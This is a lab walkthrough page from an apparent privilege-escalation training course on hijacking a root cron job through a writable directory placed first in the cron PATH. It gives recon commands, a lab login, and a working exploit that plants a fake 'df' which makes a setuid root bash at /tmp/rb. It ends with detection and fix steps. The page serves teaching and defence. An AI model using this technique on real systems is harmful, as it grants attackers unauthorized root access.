# C04 · Station B — Cron trigger · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Previous:** [[C04-Station-A-SUID-PATH]] · **Next:** [[C04-Station-C-Sudo-Wrapper-PATH]]
> **Play it on:** `hollow-backup-01` (`target-cron`), not on the PATH host
> **Full walkthrough:** [[C02-Station-D-Cron-PATH-Hijack]]
> **In one line:** root's cron sets `PATH` so a writable directory is first, then calls `df`. Your `df` runs as root on the next minute.

This station is already planted in Chapter 02. The page there is the long version.

---

## 1. Mission brief

You never edit the cron script. The crontab already points `PATH` at a directory you can write, and the job calls `df` by name. You drop a file called `df` and wait for the tick.

## 2. Recon

```bash
ssh labuser1@target-cron    # password: password123
cat /etc/cron.d/rtr-health
ls -ld /opt/maint/bin
grep df /usr/local/sbin/health-report.sh
```

You should see `PATH=/opt/maint/bin:/usr/bin:/bin` and a root job. `/opt/maint/bin` is writable. The script calls `df` with no slash.

## 3. The flaw

Cron does not use your login `PATH`. It uses the `PATH=` line in that cron file. The first directory on that line is mode `0777`. The short name `df` resolves there.

## 4. The exploit — see it first

```mermaid
flowchart LR
    A["<b>cron PATH</b><br/>/opt/maint/bin first"] --> B["<b>Your df</b><br/>copies bash to /tmp/rb"]
    B --> C["<b>after the tick</b><br/>/tmp/rb -p"]
    classDef attack fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    classDef root fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
    class A,B attack
    class C root
```

```bash
cat > /opt/maint/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /opt/maint/bin/df
```

Wait up to a minute, then:

```bash
/tmp/rb -p
cat /root/flag.txt
```

The shell cron starts dies when the job exits. `/tmp/rb -p` is the shell that stays.

## 5. Why it works

The job runs as root. Its shell searches the crontab `PATH`. Your `df` is executable and sits in the first directory, so it runs instead of `/usr/bin/df`.

## 6. Pitfalls

- The file must be named `df` and it must be executable.
- Running it yourself proves the script works. It does not prove cron ran it. Wait for the tick, then check that `/tmp/rb` exists and is setuid.
- A one-minute job is easy to miss if you only wait ten seconds.

## 7. Blue team: detect

```bash
grep PATH /etc/cron.d/* /etc/crontab
find /opt/maint/bin -type f -ls
```

A cron `PATH` whose first directory is writable is the finding. A surprise file named after a real command is the exploit in progress.

## 8. Blue team: fix

Call `/usr/bin/df` in the script. Remove the writable directory from the cron `PATH`. `chmod 755` that directory and give it to root.

## 9. What you learned

The trigger changed from "you run the program" to "root runs it on a clock." The lookup did not change. Next, sudo, which tries to ignore your `PATH` and still loses: [[C04-Station-C-Sudo-Wrapper-PATH]].
